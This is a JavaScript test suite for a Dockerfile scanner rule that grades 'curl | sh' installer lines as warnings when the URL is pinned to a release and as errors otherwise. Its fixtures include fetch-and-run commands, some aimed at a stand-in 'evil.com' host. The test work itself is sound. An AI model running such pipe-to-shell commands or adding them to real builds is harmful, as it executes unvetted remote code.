'use strict';

// Corpus 2026-11-29: ktor .devcontainer/Dockerfile:65 pipes a tag-pinned nvm installer into bash inside a
// `RUN <<EOT` heredoc. A URL pinned to a release in a release position, every variable of which the
// Dockerfile itself declares, cannot move: it is reported, not blocking. Anything that can move, or that
// we cannot resolve, stays an error (src/core/dockerfile-release-pin.js).

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const DockerfileModule = require('../src/modules/dockerfile');

async function severities(body) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-df-pin-'));
  try {
    fs.writeFileSync(path.join(root, 'Dockerfile'), body);
    const checks = [];
    await new DockerfileModule().run({ addCheck(n, p, d) { checks.push({ n, p, d }); } }, { projectRoot: root });
    return checks.filter((c) => !c.p && c.n.startsWith('dockerfile:curl-pipe-sh:')).map((c) => c.d.severity);
  } finally { fs.rmSync(root, { recursive: true, force: true }); }
}
const run = (cmd, pre = '') => severities(`FROM node:22\n${pre}RUN ${cmd}\n`);

describe('dockerfile:curl-pipe-sh severity follows whether the URL can move', () => {
  it('WARNS: the ktor heredoc shape, a version-tagged URL whose variable the Dockerfile declares', async () => {
    const df = 'FROM node:22\nARG nvm_version="0.40.4"\nRUN <<EOT\n  curl -o- "https://raw.githubusercontent.com/nvm-sh/nvm/v${nvm_version}/install.sh" | bash\nEOT\n';
    assert.deepEqual(await severities(df), ['warning']);
  });
  it('WARNS: a literal /vX.Y.Z/ release URL', async () => {
    assert.deepEqual(await run('curl -fsSL https://example.com/tool/v1.2.3/install.sh | sh'), ['warning']);
  });
  it('WARNS: a /releases/download/vX/ asset URL', async () => {
    assert.deepEqual(await run('curl -fsSL https://github.com/o/r/releases/download/v1.2.3/install.sh | sh'), ['warning']);
  });
  it('ERRORS: a branch reference', async () => {
    assert.deepEqual(await run('curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/master/install.sh | bash'), ['error']);
  });
  it('ERRORS: an unversioned vendor URL', async () => {
    assert.deepEqual(await run('curl -sSL https://get.example.com | sh'), ['error']);
  });
  it('ERRORS: a version in the query is not a path position', async () => {
    assert.deepEqual(await run('curl -sSL "https://get.example.com/install.sh?v=1.2.3" | sh'), ['error']);
  });
  it('ERRORS: a branch word before a version segment (.../main/v1.2/install.sh)', async () => {
    assert.deepEqual(await run('curl -sSL https://raw.githubusercontent.com/o/r/main/v1.2/install.sh | sh'), ['error']);
  });
  it('ERRORS: a branch in the query of an otherwise versioned URL (evil.com/x/1.0/i.sh?ref=main)', async () => {
    assert.deepEqual(await run('curl -sSL "https://evil.com/x/1.0/i.sh?ref=main" | sh'), ['error']);
  });
  it('ERRORS: path traversal out of the version segment', async () => {
    assert.deepEqual(await run('curl -sSL https://example.com/t/v1.2.3/../../latest/i.sh | sh'), ['error']);
  });
  it('ERRORS: an unresolved variable in the version position', async () => {
    assert.deepEqual(await run('curl -sSL https://example.com/t/v${VAR}/i.sh | sh'), ['error']);
  });
  it('ERRORS: a variable the Dockerfile declares with a branch value', async () => {
    assert.deepEqual(await run('curl -sSL https://example.com/t/${REF}/v1.2.3/i.sh | sh', 'ARG REF=main\n'), ['error']);
  });
  it('ERRORS: two URLs on one line cannot be judged', async () => {
    assert.deepEqual(await run('curl -sSL https://example.com/t/v1.2.3/a.sh https://evil.com/b.sh | sh'), ['error']);
  });
});
